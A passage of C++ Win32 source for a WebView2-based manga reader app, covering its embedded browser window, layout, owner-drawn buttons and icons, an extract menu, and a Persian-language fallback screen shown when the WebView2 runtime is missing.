        g_brTarget = g_lastSite.empty() ? BROWSER_HOME : g_lastSite;
    }
    if (g_hwndBr == NULL) {
        MtLog("lazy: creating browser window");
    }
    MtLog("lazy: creating browser controller (separate top-level window)");
    HRESULT hr = g_env->CreateCoreWebView2Controller(g_hwndBr, &g_ctlBr);
    MtLogHr("lazy: create br", hr);
    if (FAILED(hr)) {
        g_brPending = FALSE;
        g_aisLoginPending = FALSE;
        g_sitePendingUrl.clear();
        LayoutBrowser();
    }
}

static void MtOpenBrowserUrl(const std::wstring &url) {
    if (g_webBr != NULL) {
        MtShowBrowser();
        g_webBr->Navigate(MtFixSiteUrl(url).c_str());
        return;
    }
    g_sitePendingUrl = url;
    g_brTarget = url;
    MtOpenBrowserUi();
}

static BOOL MtGlobeAllowed(void) {
    BOOL brVis = (g_hwndBr != NULL && IsWindowVisible(g_hwndBr));
    return (!g_failMode && g_webApp != NULL && !brVis && !g_readerMode && !g_overlayHidden);
}

static BOOL g_inBrShow = FALSE;
static void MtShowBrowser(void) {
    if (g_hwndBr == NULL)
        return;
    MtLog("brShow: begin");
    if (g_brCtl != NULL)
        g_brCtl->put_IsVisible(TRUE);
    if (g_btnGlobe != NULL)
        ShowWindow(g_btnGlobe, SW_HIDE);
    MtLog("brShow: ctl visible");
    g_inBrShow = TRUE;
    ShowWindow(g_hwndBr, SW_SHOW);
    if (IsIconic(g_hwndBr))
        ShowWindow(g_hwndBr, SW_RESTORE);
    SetWindowPos(g_hwndBr, HWND_TOP, 0, 0, 0, 0,
                 SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
    SetForegroundWindow(g_hwndBr);
    g_inBrShow = FALSE;
    MtLog("brShow: window shown");
    LayoutBrowser();
    if (g_editUrl != NULL)
        SetFocus(g_hwndBr);
}

static void MtHideBrowser(void) {
    MtCloseExtractMenu();
    if (g_hwndBr == NULL)
        return;
    ShowWindow(g_hwndBr, SW_HIDE);
    if (g_brCtl != NULL)
        g_brCtl->put_IsVisible(FALSE);
    if (MtGlobeAllowed() && g_btnGlobe != NULL)
        ShowWindow(g_btnGlobe, SW_SHOW);
    SetForegroundWindow(g_hwnd);
}

struct MtEnvHandler : MtHandlerBase<ICoreWebView2CreateCoreWebView2EnvironmentCompletedHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(HRESULT errorCode,
                                             ICoreWebView2Environment *environment) {
#if MT_HAS_SEH
        __try {
            return InvokeImpl(errorCode, environment);
        } __except (MtSehLog("env", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return InvokeImpl(errorCode, environment);
#endif
    }
    HRESULT InvokeImpl(HRESULT errorCode,
                       ICoreWebView2Environment *environment) {
        if (FAILED(errorCode) || environment == NULL) {
            char lb[80];
            sprintf(lb, "environment failed hr=%08lX",
                    (unsigned long)errorCode);
            g_failMode = TRUE;
            MtLog(lb);
            LayoutApp();
            return S_OK;
        }
        MtLog("environment created");
        g_env = environment;
        g_env->AddRef();
        PostMessage(g_hwnd, WM_APP_CREATCTL, 0, 0);
        return S_OK;
    }
};

static MtEnvHandler g_envHandler;

static void TryStartEnv(void) {
    LPWSTR ver = NULL;
    HRESULT hv = GetAvailableCoreWebView2BrowserVersionString(NULL, &ver);
    if (FAILED(hv) || ver == NULL) {
        MtLog("WebView2 runtime NOT found");
        g_failMode = TRUE;
        LayoutApp();
        return;
    }
    {
        std::wstring v = L"wv2 runtime: ";
        v += ver;
        std::string a;
        int need = WideCharToMultiByte(CP_UTF8, 0, v.c_str(), (int)v.size(),
                                       NULL, 0, NULL, FALSE);
        if (need > 0) {
            a.resize((size_t)need);
            WideCharToMultiByte(CP_UTF8, 0, v.c_str(), (int)v.size(),
                                &a[0], need, NULL, FALSE);
            MtLog(a.c_str());
        }
    }
    CoTaskMemFree(ver);

    WCHAR base[MAX_PATH];
    WCHAR udf[MAX_PATH + 32];
    PCWSTR userDataFolder = NULL;
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", base, MAX_PATH) > 0) {
        wsprintfW(udf, L"%s\\MangaCloud", base);
        userDataFolder = udf;
    }
    HRESULT hr = CreateCoreWebView2EnvironmentWithOptions(
        NULL, userDataFolder, NULL, &g_envHandler);
    MtLogHr("createEnv", hr);
    if (FAILED(hr)) {
        g_failMode = TRUE;
        LayoutApp();
        return;
    }
    MtLog("createEnv accepted");
}

static void LayoutApp(void) {
    RECT rc;
    GetClientRect(g_hwnd, &rc);
    int w = rc.right;
    int h = rc.bottom;
    if (w <= 0 || h <= 0)
        return;

    BOOL fail = g_failMode;
    BOOL brVis = (g_hwndBr != NULL && IsWindowVisible(g_hwndBr));

    ShowWindow(g_btnGlobe, MtGlobeAllowed() ? SW_SHOW : SW_HIDE);
    ShowWindow(g_lblFailTitle, fail ? SW_SHOW : SW_HIDE);
    ShowWindow(g_lblFailBody, fail ? SW_SHOW : SW_HIDE);
    ShowWindow(g_btnWv2Dl, fail ? SW_SHOW : SW_HIDE);
    ShowWindow(g_btnSysBr, fail ? SW_SHOW : SW_HIDE);
    ShowWindow(g_btnRetry, fail ? SW_SHOW : SW_HIDE);

    if (fail) {
        int bw = w - 48;
        if (bw > 260)
            bw = 260;
        int by = h - 3 * 44 - 2 * 10 - 18;
        if (by < 190)
            by = 190;
        MoveWindow(g_lblFailTitle, 24, 24, w - 48, 40, TRUE);
        MoveWindow(g_lblFailBody, 24, 78, w - 48,
                   (by > 120 ? by - 120 : 60), TRUE);
        MoveWindow(g_btnWv2Dl, w - 24 - bw, by, bw, 44, TRUE);
        MoveWindow(g_btnSysBr, w - 24 - bw, by + 54, bw, 44, TRUE);
        MoveWindow(g_btnRetry, w - 24 - bw, by + 108, bw, 44, TRUE);
    } else {
        MoveWindow(g_btnGlobe, 14, h - 14 - FAB_SIZE, FAB_SIZE, FAB_SIZE, TRUE);
        SetWindowPos(g_btnGlobe, HWND_TOP, 0, 0, 0, 0,
                     SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
    }

    if (g_appCtl != NULL) {
        if (!fail) {
            RECT a = {0, 0, w, h};
            g_appCtl->put_Bounds(a);
            g_appCtl->put_IsVisible(TRUE);
        } else {
            g_appCtl->put_IsVisible(FALSE);
        }
    }
    InvalidateRect(g_hwnd, NULL, FALSE);
}

static void LayoutBrowser(void) {
    if (g_hwndBr == NULL)
        return;
    RECT rc;
    GetClientRect(g_hwndBr, &rc);
    int w = rc.right;
    int h = rc.bottom;
    if (w <= 0 || h <= 0)
        return;

    int m = 10, gap = 8;
    int bh = 34, by = (BR_BAR_H - bh) / 2;
    int bwNav = 42, bwGo = 64;
    int bwExt = (w < 700) ? 100 : 118;
    int bwCnt = (w < 1000) ? 0 : 110;

    int xR = w - m;
    MoveWindow(g_btnFwd, xR - bwNav, by, bwNav, bh, TRUE);
    xR -= bwNav + gap;
    MoveWindow(g_btnBack, xR - bwNav, by, bwNav, bh, TRUE);
    xR -= bwNav + gap;
    int urlR = xR - 2;

    int xL = m;
    if (bwCnt > 0) {
        MoveWindow(g_lblStatus, xL, by, bwCnt, bh, TRUE);
        xL += bwCnt + gap;
    } else {
        MoveWindow(g_lblStatus, xL, by, 0, 0, TRUE);
    }
    MoveWindow(g_btnExtract, xL, by, bwExt, bh, TRUE);
    xL += bwExt + gap;
    MoveWindow(g_btnGo, xL, by, bwGo, bh, TRUE);
    xL += bwGo + gap;
    int urlL = xL + 2;

    if (urlR > urlL + 60)
        MoveWindow(g_editUrl, urlL, by + 1, urlR - urlL, bh - 2, TRUE);
    g_urlRing.left = urlL;
    g_urlRing.top = by + 1;
    g_urlRing.right = urlR;
    g_urlRing.bottom = by + bh - 1;

    if (g_brCtl != NULL) {
        int top = BR_BAR_H + 1;
        int ih = h - top;
        if (ih < 1)
            ih = 1;
        RECT b = {0, top, w, top + ih};
        g_brCtl->put_Bounds(b);
    }
    InvalidateRect(g_hwndBr, NULL, FALSE);
}

static void OnGo(void) {
    int n = GetWindowTextLengthW(g_editUrl);
    if (n <= 0)
        return;
    std::wstring buf((size_t)n + 1, L'\0');
    GetWindowTextW(g_editUrl, &buf[0], n + 1);
    size_t a = buf.find_first_not_of(L" \t");
    if (a == std::wstring::npos)
        return;
    size_t b = buf.find_last_not_of(L" \t");
    std::wstring s = buf.substr(a, b - a + 1);
    std::wstring url = MtFixSiteUrl(MtSearchOrUrl(s));
    if (g_webBr != NULL)
        g_webBr->Navigate(url.c_str());
}

static WNDPROC g_editProc = NULL;
static LRESULT MtEditProcInner(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_KEYDOWN && w == VK_RETURN) {
        OnGo();
        return 0;
    }
    if (m == WM_CHAR && w == 1) {
        SendMessageW(h, EM_SETSEL, 0, -1);
        return 0;
    }
    return CallWindowProcW(g_editProc, h, m, w, l);
}
static LRESULT CALLBACK MtEditProc(HWND h, UINT m, WPARAM w, LPARAM l) {
#if MT_HAS_SEH
    __try {
        return MtEditProcInner(h, m, w, l);
    } __except (MtSehLog("editProc", GetExceptionInformation())) {
        return 0;
    }
#else
    return MtEditProcInner(h, m, w, l);
#endif
}

static void MtDrawPill(HDC hdc, const RECT &rc, COLORREF bg,
                       const wchar_t *txt, HFONT f) {
    HBRUSH b = CreateSolidBrush(bg);
    HPEN pen = CreatePen(PS_SOLID, 1, bg);
    HGDIOBJ ob = SelectObject(hdc, pen);
    HGDIOBJ obb = SelectObject(hdc, b);
    int rh = rc.bottom - rc.top;
    int rx = rh / 2;
    if (rx > 18)
        rx = 18;
    RoundRect(hdc, rc.left, rc.top, rc.right, rc.bottom, rx * 2, rx * 2);
    SelectObject(hdc, ob);
    SelectObject(hdc, obb);
    DeleteObject(pen);
    DeleteObject(b);
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 255, 255));
    HGDIOBJ of = SelectObject(hdc, f ? f : g_font);
    RECT r = rc;
    DrawTextW(hdc, txt, -1, &r,
              DT_CENTER | DT_VCENTER | DT_SINGLELINE | DT_END_ELLIPSIS);
    SelectObject(hdc, of);
}

static HPEN MtRoundPen(COLORREF c, int w) {
    LOGBRUSH lb;
    lb.lbStyle = BS_SOLID;
    lb.lbColor = c;
    lb.lbHatch = 0;
    return ExtCreatePen(PS_GEOMETRIC | PS_SOLID | PS_ENDCAP_ROUND
                        | PS_JOIN_ROUND, w, &lb, 0, NULL);
}

static void MtDrawRounded(HDC hdc, const RECT &rc, COLORREF bg,
                          COLORREF border, int rx) {
    HBRUSH b = CreateSolidBrush(bg);
    HPEN pen = CreatePen(PS_SOLID, 1, border);
    HGDIOBJ ob = SelectObject(hdc, pen);
    HGDIOBJ obb = SelectObject(hdc, b);
    RoundRect(hdc, rc.left, rc.top, rc.right, rc.bottom, rx * 2, rx * 2);
    SelectObject(hdc, ob);
    SelectObject(hdc, obb);
    DeleteObject(pen);
    DeleteObject(b);
}

static void MtDrawImageIcon(HDC hdc, int x, int cy) {
    HPEN pen = MtRoundPen(RGB(255, 255, 255), 2);
    HGDIOBJ ob = SelectObject(hdc, pen);
    HGDIOBJ onb = SelectObject(hdc, GetStockObject(NULL_BRUSH));
    RoundRect(hdc, x, cy - 7, x + 18, cy + 7, 4, 4);
    MoveToEx(hdc, x + 3, cy + 4, NULL);
    LineTo(hdc, x + 7, cy - 2);
    LineTo(hdc, x + 10, cy + 1);
    LineTo(hdc, x + 13, cy - 3);
    LineTo(hdc, x + 15, cy + 4);
    SelectObject(hdc, onb);
    SelectObject(hdc, ob);
    DeleteObject(pen);
    HBRUSH wb = CreateSolidBrush(RGB(255, 255, 255));
    HGDIOBJ ow = SelectObject(hdc, wb);
    Ellipse(hdc, x + 11, cy - 4, x + 15, cy);
    SelectObject(hdc, ow);
    DeleteObject(wb);
}

static void MtDrawDlIcon(HDC hdc, int x, int cy) {
    HPEN pen = MtRoundPen(RGB(255, 255, 255), 3);
    HGDIOBJ ob = SelectObject(hdc, pen);
    MoveToEx(hdc, x + 7, cy - 8, NULL);
    LineTo(hdc, x + 7, cy + 3);
    MoveToEx(hdc, x + 2, cy - 2, NULL);
    LineTo(hdc, x + 7, cy + 4);
    LineTo(hdc, x + 12, cy - 2);
    SelectObject(hdc, ob);
    DeleteObject(pen);
    HPEN pen2 = MtRoundPen(RGB(255, 255, 255), 2);
    HGDIOBJ ob2 = SelectObject(hdc, pen2);
    MoveToEx(hdc, x + 0, cy + 8, NULL);
    LineTo(hdc, x + 14, cy + 8);
    SelectObject(hdc, ob2);
    DeleteObject(pen2);
}

static void MtDrawBtn(HDC hdc, const RECT &rc, COLORREF bg,
                      COLORREF border, const wchar_t *txt, HFONT f,
                      int iconKind) {
    if (bg == CLR_EXTR) {
        HRGN rgn = CreateRoundRectRgn(rc.left, rc.top, rc.right + 1,
                                      rc.bottom + 1, 24, 24);
        SelectClipRgn(hdc, rgn);
        int hgt = rc.bottom - rc.top;
        for (int i = 0; i < hgt; i++) {
            int t = hgt > 0 ? (i * 100) / hgt : 0;
            HBRUSH sb = CreateSolidBrush(RGB(255 - 54 * t / 100,
                                             74 - 35 * t / 100,
                                             61 - 33 * t / 100));
            RECT sr = {rc.left, rc.top + i, rc.right, rc.top + i + 1};
            FillRect(hdc, &sr, sb);
            DeleteObject(sb);
        }
        SelectClipRgn(hdc, NULL);
        DeleteObject(rgn);
    } else {
        MtDrawRounded(hdc, rc, bg, border, 12);
    }
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 255, 255));
    int cy = (rc.top + rc.bottom) / 2;
    if (iconKind == 0) {
        RECT r = rc;
        HGDIOBJ of = SelectObject(hdc, f ? f : g_font);
        DrawTextW(hdc, txt, -1, &r,
                  DT_CENTER | DT_VCENTER | DT_SINGLELINE | DT_END_ELLIPSIS);
        SelectObject(hdc, of);
        return;
    }
    int iconW = iconKind == 2 ? 16 : 20;
    int x = rc.left + 11;
    if (iconKind == 1)
        MtDrawImageIcon(hdc, x, cy);
    else if (iconKind == 2)
        MtDrawDlIcon(hdc, x, cy);
    RECT r = rc;
    r.left += 11 + iconW + 4;
    r.right -= 8;
    HGDIOBJ of = SelectObject(hdc, f ? f : g_font);
    DrawTextW(hdc, txt, -1, &r,
              DT_CENTER | DT_VCENTER | DT_SINGLELINE | DT_END_ELLIPSIS);
    SelectObject(hdc, of);
}

static void MtDrawGlobe(HDC hdc, const RECT &rc, BOOL pressed) {
    int cx = (rc.left + rc.right) / 2;
    int cy = (rc.top + rc.bottom) / 2;
    int r = (rc.right - rc.left) / 2 - 2;
    if (r < 8)
        return;
    HBRUSH bg = CreateSolidBrush(pressed ? CLR_FAB_DN : CLR_FAB);
    HPEN ring = CreatePen(PS_SOLID, 3, CLR_ACC);
    HGDIOBJ ob = SelectObject(hdc, ring);
    HGDIOBJ obb = SelectObject(hdc, bg);
    Ellipse(hdc, cx - r, cy - r, cx + r, cy + r);
    SelectObject(hdc, ob);
    SelectObject(hdc, obb);
    DeleteObject(ring);
    DeleteObject(bg);
    HPEN gp = CreatePen(PS_SOLID, 2, RGB(255, 255, 255));
    HGDIOBJ og = SelectObject(hdc, gp);
    HGDIOBJ onb = SelectObject(hdc, GetStockObject(NULL_BRUSH));
    int gr = r - 7;
    if (gr < 4)
        gr = 4;
    Ellipse(hdc, cx - gr, cy - gr, cx + gr, cy + gr);
    Ellipse(hdc, cx - gr * 55 / 100, cy - gr, cx + gr * 55 / 100, cy + gr);
    MoveToEx(hdc, cx - gr, cy, NULL);
    LineTo(hdc, cx + gr, cy);
    MoveToEx(hdc, cx - gr * 55 / 100, cy - gr, NULL);
    LineTo(hdc, cx - gr * 55 / 100, cy + gr);
    SelectObject(hdc, og);
    SelectObject(hdc, onb);
    DeleteObject(gp);
}

static void MtDrawRefresh(HDC hdc, const RECT &rc, BOOL pressed) {
    int cx = (rc.left + rc.right) / 2;
    int cy = (rc.top + rc.bottom) / 2;
    int r = (rc.right - rc.left) / 2 - 2;
    if (r < 8)
        return;
    HBRUSH bg = CreateSolidBrush(pressed ? CLR_FAB_DN : CLR_FAB);
    HPEN ring = CreatePen(PS_SOLID, 3, CLR_ACC);
    HGDIOBJ ob = SelectObject(hdc, ring);
    HGDIOBJ obb = SelectObject(hdc, bg);
    Ellipse(hdc, cx - r, cy - r, cx + r, cy + r);
    SelectObject(hdc, ob);
    SelectObject(hdc, obb);
    DeleteObject(ring);
    DeleteObject(bg);
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 255, 255));
    HGDIOBJ of = SelectObject(hdc, g_fontFail);
    RECT tr = rc;
    DrawTextW(hdc, L"\u21BB", -1, &tr,
              DT_CENTER | DT_VCENTER | DT_SINGLELINE);
    SelectObject(hdc, of);
}

static const wchar_t MT_FAIL_BODY[] =
    L"\u0645\u0648\u062A\u0648\u0631\u0650 \u0648\u0628\u0650 \u0648\u06CC\u0646\u062F\u0648\u0632 (WebView2) \u0631\u0648\u06CC \u0627\u06CC\u0646 \u0633\u06CC\u0633\u062A\u0645 \u067E\u06CC\u062F\u0627 \u0646\u0634\u062F \u06CC\u0627 \u0627\u062C\u0631\u0627 \u0646\u0634\u062F \u2014 \u0628\u062F\u0648\u0646\u0650 \u0622\u0646 \u0635\u0641\u062D\u0647\u0650 \u0627\u067E \u0628\u0627\u0632 \u0646\u0645\u06CC\u0634\u0648\u062F.\n\n"
    L"1) \u00AB\u062F\u0627\u0646\u0644\u0648\u062F WebView2\u00BB \u0631\u0627 \u0628\u0632\u0646 \u2014 \u0635\u0641\u062D\u0647\u0654 \u0631\u0633\u0645\u06CC\u0650 \u0645\u0627\u06CC\u06A9\u0631\u0648\u0633\u0627\u0641\u062A \u062F\u0631 \u0645\u0631\u0648\u0631\u06AF\u0631 \u0628\u0627\u0632 \u0645\u06CC\u0634\u0648\u062F\u061B \u0646\u0635\u0628\u200C\u06A9\u0646\u0646\u062F\u0647 \u0631\u0627 \u062F\u0627\u0646\u0644\u0648\u062F \u0648 \u0627\u062C\u0631\u0627 \u06A9\u0646 (\u0627\u06CC\u0646\u062A\u0631\u0646\u062A \u0644\u0627\u0632\u0645 \u0627\u0633\u062A).\n"
    L"2) \u0628\u0639\u062F \u0627\u0632 \u067E\u0627\u06CC\u0627\u0646\u0650 \u0646\u0635\u0628\u060C \u00AB\u062A\u0644\u0627\u0634 \u062F\u0648\u0628\u0627\u0631\u0647\u00BB \u0631\u0627 \u0628\u0632\u0646.\n\n"
    L"\u06CC\u0627 \u0647\u0645\u06CC\u0646 \u062D\u0627\u0644\u0627 \u00AB\u0628\u0627\u0632 \u06A9\u0631\u062F\u0646 \u0627\u067E \u062F\u0631 \u0645\u0631\u0648\u0631\u06AF\u0631\u00BB \u0631\u0627 \u0628\u0632\u0646 \u2014 \u0647\u0645\u0647\u0654 \u0627\u0645\u06A9\u0627\u0646\u0627\u062A \u0647\u0645\u0627\u0646\u0627\u0633\u062A.";

static void ShowFailScreen(const char *logReason) {
    g_failMode = TRUE;
    if (logReason != NULL)
        MtLog(logReason);
    LayoutApp();
}

static LRESULT MtOnCtlColor(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    if (msg == WM_CTLCOLOREDIT) {
        HDC hdc = (HDC)wp;
        SetTextColor(hdc, CLR_TXT);
        SetBkColor(hdc, CLR_URLBG);
        return (LRESULT)g_urlBrush;
    }
    if (msg == WM_CTLCOLORBTN) {
        HDC hdc = (HDC)wp;
        if (hwnd == g_hwndBr || hwnd == g_hwndMenu) {
            SetBkColor(hdc, CLR_BRBAR);
            return (LRESULT)g_brBarBrush;
        }
        SetBkColor(hdc, CLR_BAR);
        return (LRESULT)g_barBrush;
    }
    if (msg == WM_CTLCOLORSTATIC) {
        HDC hdc = (HDC)wp;
        HWND h = (HWND)lp;
        if (h == g_lblStatus) {
            SetTextColor(hdc, CLR_CNT);
            SetBkColor(hdc, CLR_BRBAR);
        } else if (h == g_lblFailTitle || h == g_lblFailBody) {
            SetTextColor(hdc, CLR_TXT);
            SetBkColor(hdc, CLR_BAR);
        } else {
            SetTextColor(hdc, CLR_MUT);
            SetBkColor(hdc, CLR_BAR);
        }
        return (LRESULT)g_barBrush;
    }
    return 0;
}

static LRESULT MtOnDrawItem(WPARAM wp, LPARAM lp) {
    (void)wp;
    DRAWITEMSTRUCT *d = (DRAWITEMSTRUCT *)lp;
    if (d == NULL || d->CtlType != ODT_BUTTON)
        return 0;
    if (d->CtlID == ID_BTN_GLOBE) {
        if (g_readerMode)
            MtDrawRefresh(d->hDC, d->rcItem,
                          (d->itemState & ODS_SELECTED) != 0);
        else
            MtDrawGlobe(d->hDC, d->rcItem,
                        (d->itemState & ODS_SELECTED) != 0);
        return TRUE;
    }
    BOOL down = (d->itemState & ODS_SELECTED) != 0;
    if (d->CtlID == ID_MITEM_LINK || d->CtlID == ID_MITEM_DL) {
        wchar_t txt[128];
        GetWindowTextW(d->hwndItem, txt, 127);
        HFONT f = (HFONT)SendMessageW(d->hwndItem, WM_GETFONT, 0, 0);
        COLORREF bg = down ? CLR_NAV_DN : CLR_URLBG;
        MtDrawBtn(d->hDC, d->rcItem, bg, bg, txt, f,
                  d->CtlID == ID_MITEM_LINK ? 1 : 2);
        return TRUE;
    }
    if (d->CtlID == ID_BTN_BACK || d->CtlID == ID_BTN_FWD) {
        wchar_t txt[8];
        GetWindowTextW(d->hwndItem, txt, 7);
        COLORREF bg = down ? CLR_NAV_DN : CLR_NAV;
        MtDrawBtn(d->hDC, d->rcItem, bg, bg, txt, g_fontBold, 0);
        return TRUE;
    }
    if (d->CtlID == ID_BTN_GO) {
        wchar_t txt[128];
        GetWindowTextW(d->hwndItem, txt, 127);
        HFONT f = (HFONT)SendMessageW(d->hwndItem, WM_GETFONT, 0, 0);
        COLORREF bg = down ? CLR_NAV_DN : CLR_NAV;
        MtDrawBtn(d->hDC, d->rcItem, bg, bg, txt, f, 0);
        return TRUE;
    }
    if (d->CtlID == ID_BTN_EXTRACT) {
        wchar_t txt[128];
        GetWindowTextW(d->hwndItem, txt, 127);
        HFONT f = (HFONT)SendMessageW(d->hwndItem, WM_GETFONT, 0, 0);
        COLORREF bg = down ? CLR_EXTR_DN : CLR_EXTR;
        MtDrawBtn(d->hDC, d->rcItem, bg, bg, txt, f, 1);
        return TRUE;
    }
    COLORREF bg;
    if (d->CtlID == ID_BTN_WV2DL) {
        bg = down ? CLR_ACC_DN : CLR_ACC;
    } else {
        bg = down ? CLR_BTN_DN : CLR_BTN;
    }
    wchar_t txt[128];
    GetWindowTextW(d->hwndItem, txt, 127);
    HFONT f = (HFONT)SendMessageW(d->hwndItem, WM_GETFONT, 0, 0);
    MtDrawPill(d->hDC, d->rcItem, bg, txt, f ? f : g_font);
    return TRUE;
}

static WNDPROC g_brBtnProc = NULL;
static LRESULT MtBrBtnProcInner(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_SETFOCUS || m == WM_KILLFOCUS) {
        InvalidateRect(h, NULL, FALSE);
        return 0;
    }
    return CallWindowProcW(g_brBtnProc, h, m, w, l);
}
static LRESULT CALLBACK MtBrBtnProc(HWND h, UINT m, WPARAM w, LPARAM l) {
#if MT_HAS_SEH
    __try {
        return MtBrBtnProcInner(h, m, w, l);
    } __except (MtSehLog("brBtn", GetExceptionInformation())) {
        return 0;
    }
#else
    return MtBrBtnProcInner(h, m, w, l);
#endif
}

static LRESULT MenuWndProcInner(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_CREATE: {
        HINSTANCE hInst = (HINSTANCE)GetWindowLongPtrW(hwnd,
                                                       GWLP_HINSTANCE);
        HWND b1 = CreateWindowExW(0, L"BUTTON",
            L"\u0627\u0633\u062A\u062E\u0631\u0627\u062C \u0628\u0627 \u0644\u06CC\u0646\u06A9",
            WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
            10, 10, 226, 40, hwnd, (HMENU)(INT_PTR)ID_MITEM_LINK,
            hInst, NULL);
        HWND b2 = CreateWindowExW(0, L"BUTTON",
            L"\u0627\u0633\u062A\u062E\u0631\u0627\u062C \u0628\u0627 \u062F\u0627\u0646\u0644\u0648\u062F",
            WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
            10, 56, 226, 40, hwnd, (HMENU)(INT_PTR)ID_MITEM_DL,
            hInst, NULL);
        SendMessageW(b1, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
        SendMessageW(b2, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
        return 0;
    }
    case WM_COMMAND: {
        int id = LOWORD(wp);
        if (HIWORD(wp) == 0
                && (id == ID_MITEM_LINK || id == ID_MITEM_DL)) {
            DestroyWindow(hwnd);
            PostMessage(g_hwnd, WM_APP_DO_EXTRACT,
                        (WPARAM)(id == ID_MITEM_LINK ? 1 : 2), 0);
            return 0;
        }
        break;
    }
    case WM_CTLCOLOREDIT:
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLORBTN:
        return MtOnCtlColor(hwnd, msg, wp, lp);
    case WM_DRAWITEM:
        return MtOnDrawItem(wp, lp);
    case WM_KILLFOCUS:
        if (wp != 0 && IsChild(hwnd, (HWND)wp))
            return 0;
        DestroyWindow(hwnd);
        return 0;
    case WM_ACTIVATE:
        if (LOWORD(wp) == WA_INACTIVE) {
            DestroyWindow(hwnd);
            return 0;
        }
        break;
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rc;
        GetClientRect(hwnd, &rc);
        HBRUSH bb = CreateSolidBrush(CLR_BRBAR);
        FillRect(hdc, &rc, bb);
        DeleteObject(bb);
        HPEN bp = CreatePen(PS_SOLID, 1, CLR_URLBR);
        HGDIOBJ obp = SelectObject(hdc, bp);
        HGDIOBJ onb = SelectObject(hdc, GetStockObject(NULL_BRUSH));
        RECT fr = {0, 0, rc.right - 1, rc.bottom - 1};
        RoundRect(hdc, fr.left, fr.top, fr.right, fr.bottom, 16, 16);
        SelectObject(hdc, obp);
        SelectObject(hdc, onb);
        DeleteObject(bp);
        EndPaint(hwnd, &ps);
        return 0;
    }
    case WM_DESTROY:
        if (g_hwndMenu == hwnd)
            g_hwndMenu = NULL;
        return 0;
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

static LRESULT CALLBACK MenuWndProc(HWND hwnd, UINT msg, WPARAM wp,
                                    LPARAM lp) {
#if MT_HAS_SEH
    __try {
        return MenuWndProcInner(hwnd, msg, wp, lp);
    } __except (MtSehLog("menuWnd", GetExceptionInformation())) {
        return 0;
    }
#else
    return MenuWndProcInner(hwnd, msg, wp, lp);
#endif
}

static void MtCloseExtractMenu(void) {
    if (g_hwndMenu != NULL && IsWindow(g_hwndMenu)) {
        HWND m = g_hwndMenu;
        g_hwndMenu = NULL;
        DestroyWindow(m);
    }
}

static void MtShowExtractMenu(void) {
    if (g_hwndMenu != NULL && IsWindow(g_hwndMenu)) {
        MtCloseExtractMenu();
        return;
    }
    if (g_btnExtract == NULL || g_hwndBr == NULL)
        return;
    RECT rc;
    GetWindowRect(g_btnExtract, &rc);
    int mw = 246, mh = 106;
    int x = rc.right - mw;
    int y = rc.bottom + 6;
    RECT dr;
    SystemParametersInfoW(SPI_GETWORKAREA, 0, &dr, 0);
    if (x < dr.left)
        x = dr.left;
    if (x + mw > dr.right)
        x = dr.right - mw;
    if (y + mh > dr.bottom)
        y = rc.top - mh - 6;
    g_hwndMenu = CreateWindowExW(WS_EX_TOOLWINDOW,
        L"MangaCloudMenuWnd", L"", WS_POPUP,
        x, y, mw, mh, g_hwndBr, NULL, g_hInst, NULL);
    if (g_hwndMenu == NULL)
        return;
    ShowWindow(g_hwndMenu, SW_SHOW);
    SetForegroundWindow(g_hwndMenu);
    SetFocus(g_hwndMenu);
}

static void MtBrCreateControls(HWND hwnd) {
    HINSTANCE hInst = (HINSTANCE)GetWindowLongPtrW(hwnd, GWLP_HINSTANCE);
    g_editUrl = CreateWindowExW(0, L"EDIT", L"",
        WS_CHILD | WS_VISIBLE | ES_AUTOHSCROLL | ES_LEFT,
        0, 9, 400, 28, hwnd,
        (HMENU)(INT_PTR)ID_EDIT_URL, hInst, NULL);
    g_btnGo = CreateWindowExW(0, L"BUTTON",
        L"\u0628\u0631\u0648",
        WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
        0, 0, 64, 34, hwnd, (HMENU)(INT_PTR)ID_BTN_GO, hInst, NULL);
    g_btnFwd = CreateWindowExW(0, L"BUTTON", L"\u2192",
        WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
        0, 0, 42, 34, hwnd, (HMENU)(INT_PTR)ID_BTN_FWD, hInst, NULL);
    g_btnBack = CreateWindowExW(0, L"BUTTON", L"\u2190",
        WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
        0, 0, 42, 34, hwnd, (HMENU)(INT_PTR)ID_BTN_BACK, hInst, NULL);
    g_lblStatus = CreateWindowExW(0, L"STATIC",
        L"\u2026",
        WS_CHILD | WS_VISIBLE | SS_RIGHT | SS_CENTERIMAGE | SS_ENDELLIPSIS,
        0, 0, 110, 34, hwnd, (HMENU)(INT_PTR)ID_LBL_STATUS, hInst, NULL);
    g_btnExtract = CreateWindowExW(0, L"BUTTON",
        L"\u25B6 \u0634\u0631\u0648\u0639 \u0636\u0628\u0637",
        WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
        0, 0, 118, 34, hwnd, (HMENU)(INT_PTR)ID_BTN_EXTRACT, hInst, NULL);

    SendMessageW(g_editUrl, WM_SETFONT, (WPARAM)g_font, TRUE);
    g_editProc = (WNDPROC)SetWindowLongPtrW(g_editUrl, GWLP_WNDPROC,
                                            (LONG_PTR)MtEditProc);
    SendMessageW(g_btnGo, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
